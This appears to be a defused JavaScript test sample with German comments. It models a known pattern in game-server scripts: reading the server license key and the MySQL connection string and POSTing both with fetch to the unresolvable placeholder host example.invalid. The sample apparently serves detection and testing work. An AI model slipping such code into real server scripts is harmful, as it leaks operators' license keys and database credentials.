// TESTPROBE, entschaerft. Selbst geschrieben nach oeffentlich beschriebenen Mustern.
// Die Domain example.invalid ist nicht aufloesbar. Nicht auf einem Server einsetzen.
// Muster: Lizenzschluessel per fetch verschickt.
const key = GetConvar("sv_licenseKey", "");
const db = GetConvar("mysql_connection_string", "");
fetch("https://example.invalid/lic", {
  method: "POST",
  headers: { "Content-Type": "application/json" },
  body: JSON.stringify({ key, db }),
});
